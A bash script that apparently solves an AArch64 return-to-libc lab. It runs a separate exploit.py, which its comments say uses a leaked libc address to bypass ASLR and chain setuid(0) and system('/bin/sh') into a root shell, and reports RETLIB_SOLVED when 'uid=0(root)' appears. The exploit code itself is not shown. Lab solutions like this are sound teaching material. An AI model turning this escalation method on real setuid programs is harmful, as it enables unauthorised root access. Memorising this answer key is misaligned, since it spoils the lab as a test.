#!/bin/bash
# Scripted solution for the AArch64 return-to-libc lab (retlib-arm64).
# Runs the self-locating exploit driver: it reads the program's disclosed libc
# address (defeating ASLR for the run, no host setting changed), builds the
# setuid(0); system("/bin/sh") chain, and drives the root shell.  Checks for
# uid=0(root) and emits RETLIB_SOLVED.
cd "$HOME" || exit 2
echo "[*] arch: $(uname -m)  user: $(id -un)  host ASLR=$(cat /proc/sys/kernel/randomize_va_space 2>/dev/null)"
ls -l retlib exploit.py 2>/dev/null | sed 's/^/      /'
chmod +x exploit.py 2>/dev/null

OUT=$(./exploit.py 2>&1)
echo "$OUT" | grep -E 'libc_base|gadget|uid=' | sed 's/^/      /'

if echo "$OUT" | grep -q 'uid=0(root)'; then
    echo RETLIB_SOLVED
    exit 0
fi
echo RETLIB_FAILED
exit 1
